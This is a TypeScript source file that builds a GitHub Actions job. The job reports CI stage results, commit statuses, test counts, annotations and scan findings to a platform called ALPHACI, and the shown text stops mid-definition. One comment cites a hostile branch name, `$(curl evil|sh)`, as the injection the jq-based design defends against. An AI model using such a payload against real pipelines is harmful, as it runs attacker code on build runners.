import type { WorkflowStage } from '@alphaci/api-contracts';
import {
  BRANCH_EXPR,
  CHAIN_RUN_ALLOWED,
  DIRECT_BRANCH_EXPR,
  DIRECT_SHA_EXPR,
  HEAD_SHA_EXPR,
} from './constants';

/**
 * The job every stage ends with: it reports the stage's results to ALPHACI.
 */

/**
 * Best-effort reporting step that POSTs structured pipeline results to the
 * ALPHACI platform after each stage. Runs with `if: always()` so it fires on
 * success, failure, and cancellation. The curl uses `--max-time 5` and falls
 * back to a warning annotation on any error so the pipeline never fails due to
 * a reporting outage.
 *
 * Security: all GitHub context values (`github.repository`, `github.run_id`,
 * branch names, SHAs) are mapped to shell env vars in the step `env:` block
 * and referenced only as double-quoted shell variables inside the `run:` script.
 * JSON is assembled with `jq --arg` / `--argjson` so hostile branch names
 * (e.g. `$(curl evil|sh)`) cannot escape the string boundary.
 *
 * The quality stage populates `results.coverage` from the upstream test job's
 * `coverage-percent` output and the branch-policy `coverage-threshold` output.
 * Both are passed via env vars and validated as numeric before inclusion so an
 * absent or "unknown" value never corrupts the payload. All other stages send
 * an empty `results: {}`.
 *
 * Stage conclusion is derived from the upstream `needs.*.result` context (not
 * `job.status`, which only reflects this reporting job's own outcome).
 */
export function reportingJob(
  stage: WorkflowStage,
  needs: string[],
  opts?: {
    testJobId?: string;
    workJobIds?: string[];
    /**
     * The browser-suite jobs, whose counts the verify stage reports.
     *
     * A list rather than one id because uat and main each have their own job
     * and only the branch's own runs; the other is skipped and publishes
     * nothing, so the script takes whichever answered.
     */
    uiTestJobIds?: string[];
    /**
     * A job whose `skip-reason` output explains why the stage's work was left
     * out on purpose (verify: nothing was deployed). When the work did not run
     * and this output is non-empty, the stage is reported as skipped with it.
     */
    skipReasonJobId?: string;
  },
) {
  // Only the chained stages have a context job to read from.
  const chained = stage !== 'access';
  const isQuality = stage === 'quality';
  const testJobId = opts?.testJobId;
  const uiTestJobIds = opts?.uiTestJobIds ?? [];
  const skipReasonJobId = opts?.skipReasonJobId;

  /*
   * The jobs that ARE the stage, as opposed to the ones that let it start.
   *
   * Every stage needs `validate-access`, and in the two later stages it is
   * plumbing: it re-checks the caller and then hands over to the work. Asking
   * "did any job succeed?" therefore answered yes as soon as that gate passed,
   * which is not the same question as "did this stage do anything", and the
   * gap between the two is what produced 24 package rows reporting a success
   * with an empty payload. Naming the work explicitly closes it.
   *
   * Defaults to `needs` for a stage whose needs ARE its work, which is the
   * access stage: the gate is the only thing it does.
   */
  const workJobIds = opts?.workJobIds ?? needs;
  const workRanExpr = workJobIds
    .map((jobId) => `needs.${jobId}.result != 'skipped'`)
    .join(' || ');

  // env vars injected into the step — NO ${{ }} inside the run: script
  const stepEnv: Record<string, string> = {
    ALPHACI_TOKEN: '${{ secrets.ALPHACI_TOKEN }}',
    ALPHACI_REPORT_URL: '${{ secrets.ALPHACI_REPORT_URL }}',
    GH_REPO: '${{ github.repository }}',
    GH_BRANCH: `\${{ ${chained ? BRANCH_EXPR : DIRECT_BRANCH_EXPR} }}`,
    GH_SHA: chained ? HEAD_SHA_EXPR : DIRECT_SHA_EXPR,
    GH_RUN_ID: '${{ github.run_id }}',
    GITHUB_TOKEN: '${{ github.token }}',
    /*
     * The commit-status context this stage posts under.
     *
     * A chained stage runs via `workflow_run`, and GitHub does not attach those
     * runs to a pull request as checks — so the stage that runs the tests was
     * invisible to branch protection, which could only require the 5-second
     * `env-guard`. A commit status is the one verdict from a workflow_run chain
     * that protection can see, and it lands on the sha `pipeline-context`
     * resolved, not the branch head GitHub would have guessed.
     */
    STATUS_CONTEXT: `alphaci/${stage}`,
    STAGE_FAILED: "${{ contains(needs.*.result, 'failure') }}",
    STAGE_CANCELLED: "${{ contains(needs.*.result, 'cancelled') }}",
    /*
     * Whether this stage's actual work ran, rather than whether any job did.
     *
     * `skipped` is neither failure nor cancelled, so without this a stage whose
     * work never started fell through to "success" — see the conclusion block
     * below for what that produced.
     */
    STAGE_WORK_RAN: `\${{ ${workRanExpr} }}`,
  };

  if (skipReasonJobId) {
    stepEnv['SKIP_REASON'] =
      `\${{ needs.${skipReasonJobId}.outputs.skip-reason }}`;
  }

  if (isQuality && testJobId) {
    stepEnv['COVERAGE_PCT'] =
      `\${{ needs.${testJobId}.outputs.coverage-percent }}`;
    stepEnv['COVERAGE_THRESHOLD'] =
      '${{ needs.branch-policy.outputs.coverage-threshold }}';
    /*
     * Counts and failing test NAMES, so the product can say
     * "2 test(s) failed: HealthTests.ReturnsServiceName" instead of handing
     * over a log and letting someone read it.
     *
     * A central workflow that does not publish these outputs yields empty
     * strings, and the script then omits `tests` entirely. A pipeline pinned
     * to an older ref therefore reports exactly as it did before, rather
     * than failing on an output it has never heard of.
     */
    stepEnv['TESTS_TOTAL'] = `\${{ needs.${testJobId}.outputs.tests-total }}`;
    stepEnv['TESTS_PASSED'] = `\${{ needs.${testJobId}.outputs.tests-passed }}`;
    stepEnv['TESTS_FAILED'] = `\${{ needs.${testJobId}.outputs.tests-failed }}`;
    stepEnv['TESTS_FAILURES'] =
      `\${{ needs.${testJobId}.outputs.tests-failures }}`;
    /*
     * Which packages are vulnerable, not just that the audit failed.
     *
     * The security job is named 'security' on every stack, which is why one
     * set of reads serves .NET and Node alike: dotnet-audit.yml and
     * security-scan.yml both publish these.
     */
    stepEnv['VULN_CRITICAL'] =
      '${{ needs.security.outputs.vulnerabilities-critical }}';
    stepEnv['VULN_HIGH'] = '${{ needs.security.outputs.vulnerabilities-high }}';
    stepEnv['VULN_ITEMS'] =
      '${{ needs.security.outputs.vulnerabilities-items }}';
    /*
     * Findings from the gates whose counts were computed and discarded.
     *
     * gitleaks-scan, dotnet-license-scan and dotnet-sbom each publish a count
     * and nothing read them. It matters most on dev, where these gates are
     * advisory: the job passes, so its conclusion says nothing, and the count
     * is the only thing separating 'clean' from '3 secrets found, not blocking
     * on this branch'.
     *
     * Read only when the toolchain actually declares the job. Node fills four
     * quality slots and has no licence inventory to take; `needs.licenses` there
     * would name a job that is not in `needs`, which evaluates to empty and
     * would post a count of nothing as though it were a count of zero.
     */
    const countOutputs: Record<string, [string, string][]> = {
      secrets: [
        ['SECRETS_FINDINGS', 'findings-count'],
        // Rule and location. The secret value is absent by construction
        // upstream — see gitleaks-scan.yml — because a report that carries it
        // has leaked it into somewhere more people can read than the repo.
        ['SECRETS_ITEMS', 'findings-items'],
      ],
      licenses: [
        ['LICENSE_FORBIDDEN', 'forbidden-count'],
        ['LICENSE_ITEMS', 'forbidden-items'],
        // Kept apart from the forbidden count on purpose: "this one is
        // disallowed" and "we could not tell" need different responses, and
        // merging them either buries a real hit or invents one.
        ['LICENSE_UNKNOWN', 'unknown-count'],
      ],
      sbom: [['SBOM_COMPONENTS', 'component-count']],
    };

    for (const [jobId, outputs] of Object.entries(countOutputs)) {
      if (!workJobIds.includes(jobId)) {
        continue;
      }
      for (const [envName, output] of outputs) {
        stepEnv[envName] = `\${{ needs.${jobId}.outputs.${output} }}`;
      }
    }

    /*
     * What SonarCloud actually said, not just whether it passed.
     *
     * `sonar` is in the reporting job's `needs` on every stack, so these are
     * read unconditionally — unlike the counts above, which belong to jobs only
     * some toolchains declare. A repository without Sonar credentials skips the
     * job, the outputs arrive empty, and the guards below leave the key out.
     *
     * Without these the product could say "sonar failed" and nothing else,
     * which is an instruction to go and read SonarCloud — the thing this is
     * supposed to remove.
     */
    stepEnv['SONAR_GATE'] = '${{ needs.sonar.outputs.gate-status }}';
    /*
     * Why the analysis could not run, when the cause is a setting.
     *
     * It cannot arrive as an annotation: a workflow-level error is attributed
     * to `.github`, and those are filtered out because the runner's own
     * "Process completed with exit code 1" arrives the same way and says
     * nothing. So the reason travels as an output or not at all.
     */
    stepEnv['SONAR_BLOCKED_BY'] = '${{ needs.sonar.outputs.blocked-by }}';
    stepEnv['SONAR_CONDITIONS'] =
      '${{ needs.sonar.outputs.failed-conditions }}';
    stepEnv['SONAR_MEASURES'] = '${{ needs.sonar.outputs.measures }}';
    /*
     * The most severe issues on new code (rule, file, line, message), so a
     * developer gets the place to fix and not only a count. Empty from a
     * central workflow that does not collect them; the guard leaves it out.
     */
    stepEnv['SONAR_ISSUES'] = '${{ needs.sonar.outputs.issues }}';
  }

  /*
   * The browser suite's counts and failing test names.
   *
   * The verify stage used to publish `results: {}`, so a Playwright run that
   * executed forty tests and failed three reported one word — and the three
   * names existed only inside an uploaded artifact nothing reads. These are
   * the same four outputs a unit-test workflow publishes, so the browser suite
   * arrives through `results.tests` and renders beside every other tool rather
   * than needing a surface of its own.
   *
   * One set per branch job, because only the branch's own job runs and the
   * other is skipped; the script below takes whichever answered.
   */
  uiTestJobIds.forEach((jobId, index) => {
    const slot = String(index);
    stepEnv[`E2E_TOTAL_${slot}`] = `\${{ needs.${jobId}.outputs.tests-total }}`;
    stepEnv[`E2E_PASSED_${slot}`] =
      `\${{ needs.${jobId}.outputs.tests-passed }}`;
    stepEnv[`E2E_FAILED_${slot}`] =
      `\${{ needs.${jobId}.outputs.tests-failed }}`;
    stepEnv[`E2E_FAILURES_${slot}`] =
      `\${{ needs.${jobId}.outputs.tests-failures }}`;
    /*
     * The names of the tests that PASSED, as a one-line JSON array. Passed
     * through env like the other outputs and never interpolated into the
     * script body, so a long list cannot push the generated run block towards
     * GitHub's 21,000-character expression limit: the expression is this one
     * short reference, and the value is read as a shell variable.
     */
    stepEnv[`E2E_PASSES_${slot}`] =
      `\${{ needs.${jobId}.outputs.tests-passes }}`;
    /*
     * Every test with what it checks, its steps and its full error, as a
     * one-line JSON array (failures first, capped by the central workflow).
     * By reference through env for the same 21,000-character reason.
     */
    stepEnv[`E2E_CASES_${slot}`] = `\${{ needs.${jobId}.outputs.tests-cases }}`;
  });

  const scriptLines = [
    "# Put this stage's verdict on the commit, where branch protection can",
    '# require it.',
    '#',
    '# Defined before anything that can exit, and called on every path that',
    '# reaches a verdict, because a REQUIRED status that never arrives leaves a',
    '# pull request pending for ever. Blocking every merge is a worse failure',
    '# than the one this is here to prevent, so the ordering is deliberate.',
    '#',
    '# Never fails the stage. A green pipeline must not turn red because GitHub',
    '# would not take a status, but a silently broken status path is how a gate',
    '# stops gating without anyone noticing - so it warns, loudly, in the log.',
    'post_commit_status() {',
    '  if [ -z "${GH_SHA}" ]; then',
    '    echo "::warning::No commit sha resolved, so no ${STATUS_CONTEXT} status was posted."',
    '    return 0',
    '  fi',
    '  STATUS_PAYLOAD=$(jq -n \\',
    '    --arg state "$1" \\',
    '    --arg description "$2" \\',
    '    --arg context "$STATUS_CONTEXT" \\',
    '    --arg url "https://github.com/${GH_REPO}/actions/runs/${GH_RUN_ID}" \\',
    "    '{state:$state,description:$description,context:$context,target_url:$url}')",
    '  curl -sf --max-time 5 \\',
    '    -X POST "https://api.github.com/repos/${GH_REPO}/statuses/${GH_SHA}" \\',
    '    -H "Authorization: Bearer ${GITHUB_TOKEN}" \\',
    '    -H "Accept: application/vnd.github+json" \\',
    '    -d "$STATUS_PAYLOAD" >/dev/null \\',
    '    || echo "::warning::Could not post the ${STATUS_CONTEXT} status. Branch protection requiring it will hold this commit as pending."',
    '}',
    '',
    '# Derive stage conclusion from upstream needs results',
    'if [ "$STAGE_FAILED" = "true" ]; then',
    '  CONCLUSION="failure"',
    '  post_commit_status "failure" "The ${STATUS_CONTEXT#alphaci/} stage failed."',
    'elif [ "$STAGE_CANCELLED" = "true" ]; then',
    '  CONCLUSION="cancelled"',
    '  post_commit_status "error" "The ${STATUS_CONTEXT#alphaci/} stage was cancelled."',
    ...(skipReasonJobId
      ? [
          'elif [ "$STAGE_WORK_RAN" != "true" ] && [ -n "${SKIP_REASON:-}" ]; then',
          '  # The work was left out ON PURPOSE and the stage knows why: there was',
          '  # nothing deployed to test. Reported with the reason, so the product',
          '  # shows "not run, because..." instead of a stage that stalls.',
          '  #',
          '  # No commit status, for the reason given below: a green status would',
          '  # say this commit cleared a stage that never examined it.',
          '  CONCLUSION="success"',
          '  SKIPPED="true"',
        ]
      : []),
    'elif [ "$STAGE_WORK_RAN" != "true" ]; then',
    '  # THE WORK OF THIS STAGE NEVER RAN.',
    '  #',
    '  # Two ways to get here. The stage before it did not pass, so the access',
    '  # gate skipped and everything needing it skipped in turn; or the gate',
    '  # passed but the work is branch-scoped and this branch is not one it',
    '  # builds — a pull request into dev, whose head branch is the PR branch.',
    '  # `skipped` is neither failure nor cancelled, so this used to fall',
    '  # through to "success" and the platform recorded a package stage that',
    '  # built nothing and deployed nothing as a green deploy.',
    '  #',
    '  # Reporting nothing is the honest answer. When an earlier stage failed,',
    '  # it is also the complete one: a stage with no report resolves on read',
    '  # as `blocked`, naming the stage that stopped it. When the gate passed',
    '  # and only the branch scope skipped the work, the reader currently sees',
    '  # `pending`, which is imprecise but not a lie — unlike the `success` it',
    '  # replaces. Saying `skipped` outright would need a migration.',
    '  echo "This stage did no work, so there is nothing to report."',
    '  echo "Either the stage before it did not pass, or this branch is not one"',
    '  echo "this stage builds."',
    '  # NO STATUS EITHER, deliberately.',
    '  #',
    '  # A green status here would say this commit cleared a stage that never',
    '  # examined it - the same claim as the package rows that recorded a build',
    '  # of nothing as a successful deploy, moved to the one place that decides',
    '  # whether code reaches uat and main.',
    '  #',
    '  # The cost is that only a stage which ALWAYS does work can safely be a',
    '  # required check: require one that skips on some branches and those pull',
    '  # requests wait for a status that is never coming. `quality` runs on',
    '  # every branch and is the one meant to be required; package and verify',
    '  # are branch-scoped and are published for reading, not for gating.',
    '  exit 0',
    'else',
    '  CONCLUSION="success"',
    '  post_commit_status "success" "The ${STATUS_CONTEXT#alphaci/} stage passed."',
    'fi',
    '',
    '# Capture WHY the stage failed: the job, the step inside it that failed,',
    '# and the annotations GitHub recorded (lint errors, failing tests,',
    '# compiler output). Without these the product can only say THAT a stage',
    '# failed, which is what sent people to GitHub to learn anything useful.',
    'FAILED_JOBS=""',
    'ANNOTATIONS="[]"',
    'CHECKS="[]"',
    '',
    '# ALWAYS fetch, on success as well as failure.',
    '#',
    '# This used to sit behind `if [ "$CONCLUSION" = "failure" ]`, which meant',
    '# the branch that most needs the detail never collected any. On dev the',
    '# gates are advisory - `fail-on-warning` is false - so a stage carrying',
    '# twelve real diagnostics still concludes SUCCESS, skipped the capture',
    '# entirely, and the developer saw a green tick and a coverage number.',
    '# The warnings that would block them at uat were recorded nowhere, on the',
    '# one branch where there was still time to fix them.',
    'JOBS_JSON=$(curl -sf --max-time 10 -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/$GH_REPO/actions/runs/$GH_RUN_ID/jobs?filter=latest" || printf \'{"jobs":[]}\')',
    '',
    '# Every job, with what it concluded - the per-TOOL view.',
    '#',
    '# A stage status answers "did the quality stage pass". It cannot answer',
    '# "did the licence scan pass", and one red bar covering seven tools sends',
    '# the reader to GitHub to find out which one. The reporting job is the only',
    '# place that can see all of them at once, so it is the place that lists them.',
    '#',
    '# The reporting job itself is excluded: it is still running, so its',
    '# conclusion is null, and it is plumbing rather than a check anyone asked for.',
    'CHECKS=$(printf \'%s\' "$JOBS_JSON" | jq -c \'[.jobs[]? | select(.name != "report-results") | {name: .name, conclusion: (.conclusion // "running"), startedAt: .started_at, completedAt: .completed_at}]\' || printf \'[]\')',
    '',
    'if [ "$CONCLUSION" = "failure" ]; then',
    '  FAILED_JOBS=$(printf \'%s\' "$JOBS_JSON" | jq -r \'.jobs[] | select(.conclusion == "failure") | . as $job | (([$job.steps[]? | select(.conclusion == "failure") | .name] | first) // "") as $step | if $step == "" then "Failed GitHub Actions job: \\($job.name)" else "Failed GitHub Actions job: \\($job.name) > \\($step)" end\' | head -n 5 || true)',
    'fi',
    '',
    '# Annotations are the actual diagnostics - "Program.cs:11 Await RunAsync',
    '# instead of blocking". Collected from every job that ran, not only the',
    '# failed ones, because an advisory job on dev reports its findings as',
    '# annotations and passes. Those ARE the errors the developer needs.',
    '#',
    '# A job id is its check-run id for Actions, so one id addresses both.',
    '# Failed jobs first, so a capped list keeps the diagnostics that explain a',
    '# failure ahead of the advisory noise from jobs that passed.',
    'ANNOTATION_IDS=$(printf \'%s\' "$JOBS_JSON" | jq -r \'[.jobs[]? | select(.name != "report-results")] | sort_by(.conclusion != "failure") | .[].id\' | head -n 8)',
    'for JOB_ID in $ANNOTATION_IDS; do',
    '  JOB_ANN=$(curl -sf --max-time 10 -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" "https://api.github.com/repos/$GH_REPO/check-runs/$JOB_ID/annotations" || printf \'[]\')',
    '  # Keep the annotations that point at CODE, at any level.',
    '  #',
    '  # Filtering on annotation_level == "failure" looked right and threw away',
    '  # every useful annotation. A Roslyn analyzer or formatter reports its',
    '  # diagnostics as WARNINGS - "Program.cs:11 Await RunAsync instead" -',
    '  # while the only failure-level annotation is the runner\'s own "Process',
    '  # completed with exit code 1", whose path is the workflow file. So the',
    '  # filter kept the one annotation that says nothing and discarded every',
    '  # one that named the actual problem.',
    '  #',
    '  #',
    '  # `.github` paths ARE kept when the level is failure. Every `::error::` a',
    '  # workflow step prints is attributed to `.github` - "AlphaCI refused the',
    '  # release (HTTP 502)", "Repository variable VERCEL_ALIAS is not set" - and',
    '  # dropping that path dropped the only place the real reason was written.',
    '  # The runner\'s own "Process completed with exit code N" arrives the same',
    '  # way and says nothing, so that one stays filtered (second select).',
    '  #',
    '  # Deduplicated because a solution built more than once (analyze, then',
    '  # sonar) reports the same diagnostic on each pass.',
    '  ANNOTATIONS=$(printf \'%s %s\' "$ANNOTATIONS" "$JOB_ANN" | jq -s -c \'add | map(select(.path and ((.path | startswith(".github") | not) or .annotation_level == "failure"))) | map(select(.message and (.message | test("Process completed with exit code") | not))) | map({path: .path, line: .start_line, level: .annotation_level, title: .title, message: .message}) | unique_by([.path, .line, .message]) | .[0:20]\' || printf \'%s\' "$ANNOTATIONS")',
    'done',
    '',
    '# Build results sub-object (reads from job outputs)',
    'RESULTS="{}"',
    ...(skipReasonJobId
      ? [
          'if [ "${SKIPPED:-}" = "true" ]; then',
          '  RESULTS=$(jq -n -c --arg reason "$SKIP_REASON" \'{skipped:{reason:$reason}}\')',
          'fi',
        ]
      : []),
    ...(uiTestJobIds.length > 0
      ? [
          '',
          '# The browser suite, reported the way every other test job is.',
          '#',
          '# Only one branch job runs, so the first slot carrying a number is',
          '# the one that answered. A suite whose project has not enabled the',
          '# json reporter publishes nothing, and `tests` is left out entirely',
          '# rather than posted as zeros - "no tests failed" and "we could not',
          '# tell" must not look the same.',
          'for slot in ' +
            uiTestJobIds.map((_, index) => String(index)).join(' ') +
            '; do',
          '  eval "e2e_total=\\${E2E_TOTAL_${slot}:-}"',
          '  if ! echo "$e2e_total" | grep -qE \'^[0-9]+$\'; then continue; fi',
          '  if [ "$e2e_total" -eq 0 ]; then continue; fi',
          '  eval "e2e_passed=\\${E2E_PASSED_${slot}:-0}"',
          '  eval "e2e_failed=\\${E2E_FAILED_${slot}:-0}"',
          '  eval "e2e_failures=\\${E2E_FAILURES_${slot}:-[]}"',
          '  eval "e2e_passes=\\${E2E_PASSES_${slot}:-}"',
          '  eval "e2e_cases=\\${E2E_CASES_${slot}:-}"',
          '  # The passing names are optional and fail-soft: an older central',
          '  # workflow publishes none, and a malformed value must not cost the',
          '  # whole report. Anything that is not a JSON array of strings is',
          '  # dropped, and the list is capped to what ingest accepts (500 names',
          '  # of at most 500 characters). An empty array is kept - it means',
          '  # "ran, nothing passed" - while a missing one is left out, so ALPHACI',
          '  # knows to fall back to inference for that run.',
          '  if [ -n "$e2e_passes" ] && printf \'%s\' "$e2e_passes" | jq -e \'type == "array" and all(.[]; type == "string")\' >/dev/null 2>&1; then',
          "    e2e_passes=$(printf '%s' \"$e2e_passes\" | jq -c '[.[:500][] | .[0:500]]')",
          '  else',
          '    e2e_passes=',
          '  fi',
          '  # The per-test detail is optional and fail-soft like the names: an',
          '  # older central workflow publishes none, and anything that is not an',
          '  # array of objects is dropped rather than costing the report. Capped',
          '  # to what ingest accepts (50).',
          '  if [ -n "$e2e_cases" ] && printf \'%s\' "$e2e_cases" | jq -e \'type == "array" and all(.[]; type == "object")\' >/dev/null 2>&1; then',
          "    e2e_cases=$(printf '%s' \"$e2e_cases\" | jq -c '.[:50]')",
          '  else',
          '    e2e_cases=',
          '  fi',
          '  E2E_TESTS=$(jq -n \\',
          '    --argjson total "$e2e_total" \\',
          '    --argjson passed "${e2e_passed:-0}" \\',
          '    --argjson failed "${e2e_failed:-0}" \\',
          '    --argjson failures "${e2e_failures:-[]}" \\',
          '    --argjson passes "${e2e_passes:-null}" \\',
          '    --argjson cases "${e2e_cases:-null}" \\',
          "    '{total:$total,passed:$passed,failed:$failed,failures:$failures} + (if $passes == null then {} else {passes:$passes} end) + (if $cases == null then {} else {cases:$cases} end)')",
          '  RESULTS=$(printf \'%s\' "$RESULTS" | jq -c --argjson tests "$E2E_TESTS" \'. + {tests:$tests}\')',
          '  break',
          'done',
        ]
      : []),
    ...(isQuality && testJobId
      ? [
          '',
          '# Include coverage only when COVERAGE_PCT is a real number',
          '# (central workflows emit "unknown" when coverage is not available)',
          'if echo "$COVERAGE_PCT" | grep -qE \'^[0-9]+([.][0-9]+)?$\'; then',
          '  RESULTS=$(jq -n \\',
          '    --argjson pct "$COVERAGE_PCT" \\',
          '    --argjson threshold "${COVERAGE_THRESHOLD:-0}" \\',
          '    \'{"coverage":{"pct":$pct,"threshold":$threshold}}\')',
          'fi',
          '',
          '# Include the test counts and failing names when the central workflow',
          '# published them. An older ref publishes nothing, so these arrive empty',
          '# and `tests` is simply left out of the payload.',
          'if echo "$TESTS_TOTAL" | grep -qE \'^[0-9]+$\' && [ "$TESTS_TOTAL" -gt 0 ]; then',
          '  TESTS=$(jq -n \\',
          '    --argjson total "$TESTS_TOTAL" \\',
          '    --argjson passed "${TESTS_PASSED:-0}" \\',
          '    --argjson failed "${TESTS_FAILED:-0}" \\',
          '    --argjson failures "${TESTS_FAILURES:-[]}" \\',
          "    '{total:$total,passed:$passed,failed:$failed,failures:$failures}')",
          '  RESULTS=$(printf \'%s\' "$RESULTS" | jq -c --argjson tests "$TESTS" \'. + {tests:$tests}\')',
          'fi',
          '',
          '# Include the vulnerability counts when the security job published them.',
          '# Same guard as the tests: an older central ref publishes nothing, so these',
          '# arrive empty and `security` is left out rather than posted as null.',
          'if echo "$VULN_CRITICAL$VULN_HIGH" | grep -qE \'^[0-9]+$\'; then',
          '  SECURITY=$(jq -n \\',
          '    --argjson critical "${VULN_CRITICAL:-0}" \\',
          '    --argjson high "${VULN_HIGH:-0}" \\',
          '    --argjson items "${VULN_ITEMS:-[]}" \\',
          "    '{critical:$critical,high:$high,items:$items}')",
          '  RESULTS=$(printf \'%s\' "$RESULTS" | jq -c --argjson security "$SECURITY" \'. + {security:$security}\')',
          'fi',
          '',
          '# Counts from the advisory gates, so "passed" can be told apart from',
          '# "passed with findings".',
          '#',
          '# On dev these three do not block, so their job conclusion is `success`',
          '# whether they found nothing or found nine. The count is the only thing',
          '# that separates the two, and without it the developer reads a green tick',
          '# and promotes into a uat run that fails on exactly what dev already knew.',
          '#',
          '# Absent when the toolchain does not declare the job, so an empty string',
          '# leaves the key out rather than posting 0 - which would claim a clean',
          '# scan for a scan that never ran.',
          'FINDINGS="{}"',
          'if echo "$SECRETS_FINDINGS" | grep -qE \'^[0-9]+$\'; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson n "$SECRETS_FINDINGS" \'. + {secrets:$n}\')',
          'fi',
          'if echo "$LICENSE_FORBIDDEN" | grep -qE \'^[0-9]+$\'; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson n "$LICENSE_FORBIDDEN" \'. + {forbiddenLicenses:$n}\')',
          'fi',
          'if echo "$SBOM_COMPONENTS" | grep -qE \'^[0-9]+$\'; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson n "$SBOM_COMPONENTS" \'. + {sbomComponents:$n}\')',
          'fi',
          'if echo "$LICENSE_UNKNOWN" | grep -qE \'^[0-9]+$\'; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson n "$LICENSE_UNKNOWN" \'. + {undeterminedLicenses:$n}\')',
          'fi',
          '',
          '# The lists, not just the totals. A count cannot be acted on: it says a',
          '# problem exists and leaves finding it as homework.',
          '#',
          '# The secret VALUES are not here and must never be. gitleaks-scan.yml',
          '# selects rule and location only, so what arrives is already safe to',
          '# store and to render.',
          'if printf \'%s\' "${SECRETS_ITEMS:-}" | jq -e \'type == "array" and length > 0\' >/dev/null 2>&1; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson i "$SECRETS_ITEMS" \'. + {secretItems:$i}\')',
          'fi',
          'if printf \'%s\' "${LICENSE_ITEMS:-}" | jq -e \'type == "array" and length > 0\' >/dev/null 2>&1; then',
          '  FINDINGS=$(printf \'%s\' "$FINDINGS" | jq -c --argjson i "$LICENSE_ITEMS" \'. + {licenseItems:$i}\')',
          'fi',
          'if [ "$FINDINGS" != "{}" ]; then',
          '  RESULTS=$(printf \'%s\' "$RESULTS" | jq -c --argjson findings "$FINDINGS" \'. + {findings:$findings}\')',
          'fi',
          '',
          '# What SonarCloud said, so nobody has to open SonarCloud to read it.',
          '#',
          '# The gate alone is the same problem one level up: "ERROR" tells a',
          '# reader something is wrong and nothing about what. The conditions',
          '# carry the metric, the actual value and the threshold, which is the',
          '# difference between "quality gate failed" and "new coverage 61.2 is',
          '# below the required 80".',
          '#',
          '# UNKNOWN is kept rather than dropped: it means the analysis ran and',
          '# the gate could not be read, which is a different thing from a gate',
          '# that passed, and silently treating it as clean is how a broken',
          '# reporting path starts looking like a healthy project.',
          'SONAR="{}"',
          '# Why the analysis could not run, when the cause is a setting rather',
          '# than the code. Carried as a fact because it cannot arrive any other',
          '# way: a workflow-level error is attributed to `.github`, and those',
          '# annotations are filtered out.',
          'if [ -n "$SONAR_BLOCKED_BY" ]; then',
          '  SONAR=$(printf \'%s\' "$SONAR" | jq -c --arg b "$SONAR_BLOCKED_BY" \'. + {blockedBy:$b}\')',
          'fi',
          'if [ -n "$SONAR_GATE" ]; then',
          '  SONAR=$(printf \'%s\' "$SONAR" | jq -c --arg gate "$SONAR_GATE" \'. + {gate:$gate}\')',
          'fi',
          'if printf \'%s\' "${SONAR_CONDITIONS:-}" | jq -e \'type == "array" and length > 0\' >/dev/null 2>&1; then',
          '  SONAR=$(printf \'%s\' "$SONAR" | jq -c --argjson c "$SONAR_CONDITIONS" \'. + {failedConditions:$c}\')',
          'fi',
          'if printf \'%s\' "${SONAR_MEASURES:-}" | jq -e \'type == "object" and length > 0\' >/dev/null 2>&1; then',
          '  SONAR=$(printf \'%s\' "$SONAR" | jq -c --argjson m "$SONAR_MEASURES" \'. + {measures:$m}\')',
          'fi',
          'if printf \'%s\' "${SONAR_ISSUES:-}" | jq -e \'type == "array" and length > 0 and all(.[]; type == "object")\' >/dev/null 2>&1; then',
          '  SONAR=$(printf \'%s\' "$SONAR" | jq -c --argjson i "$SONAR_ISSUES" \'. + {issues:$i[:20]}\')',
          'fi',
          'if [ "$SONAR" != "{}" ]; then',
          '  RESULTS=$(printf \'%s\' "$RESULTS" | jq -c --argjson sonar "$SONAR" \'. + {sonar:$sonar}\')',
          'fi',
        ]
      : []),
    '',
    '# Build and POST the payload with jq — no string interpolation of context values',
    'PAYLOAD=$(jq -n \\',
    '  --arg repo     "$GH_REPO" \\',
    '  --arg branch   "$GH_BRANCH" \\',
    '  --arg sha      "$GH_SHA" \\',
    '  --argjson runId "$GH_RUN_ID" \\',
    `  --arg stage    "${stage}" \\`,
    '  --arg conclusion "$CONCLUSION" \\',
    '  --arg rawLogs "$FAILED_JOBS" \\',
    '  --argjson results "$RESULTS" \\',
    '  --argjson annotations "$ANNOTATIONS" \\',
    '  --argjson checks "$CHECKS" \\',
    "  '{repoFullName:$repo,branch:$branch,commitSha:$sha,runId:$runId,stage:$stage,conclusion:$conclusion,results:$results,rawLogs:$rawLogs,annotations:$annotations,checks:$checks}')",
    'curl -sf --max-time 5 \\',
    '  -X POST "$ALPHACI_REPORT_URL" \\',
    '  -H "Authorization: Bearer $ALPHACI_TOKEN" \\',
    '  -H "Content-Type: application/json" \\',
    '  -d "$PAYLOAD" \\',
    '  || echo "::warning::Failed to report pipeline results to ALPHACI"',
  ];

  return {
    // `always()` would otherwise run it, with ALPHACI_TOKEN, after a fork's
    // run skipped the whole stage (see CHAIN_RUN_ALLOWED).
    if: `\${{ always() && (${CHAIN_RUN_ALLOWED}) }}`,
    needs,
    runs_on: 'ubuntu-latest',
    /*
     * Granted on this job alone, so reading run metadata cannot widen what the
     * build and deploy jobs are allowed to do.
     *
     * `actions: read` is what makes failure capture work AT ALL on a private
     * repository. Declaring `permissions:` sets every unlisted scope to none,
     * and the jobs API needs `actions: read` unless the repository is public,
     * where the same data is readable without it. That is exactly why the
     * failed job name was recorded for every public test repo and for none of
     * the private ones: the call 401'd and `|| true` swallowed it. Private is
     * the default for real customers, so the product was blind precisely where
     * it mattered.
     *
     * `checks: read` is for the annotations, which carry the file, line and
     * message of each individual error.
     *
     * `statuses: write` is what lets this job put the stage's verdict on the
     * commit. A chained stage runs via `workflow_run` and never appears as a
     * pull-request check, so without this the only thing branch protection
     * could require was a five-second environment check - and a pull request
     * into uat could be merged with every test failing.
     */
    permissions: {
      contents: 'read',
      actions: 'read',
      checks: 'read',
      statuses: 'write',
    },
    env: {
      ALPHACI_TOKEN: '${{ secrets.ALPHACI_TOKEN }}',
      ALPHACI_REPORT_URL: '${{ secrets.ALPHACI_REPORT_URL }}',
    },
    steps: [
      {
        name: 'Report stage results to ALPHACI',
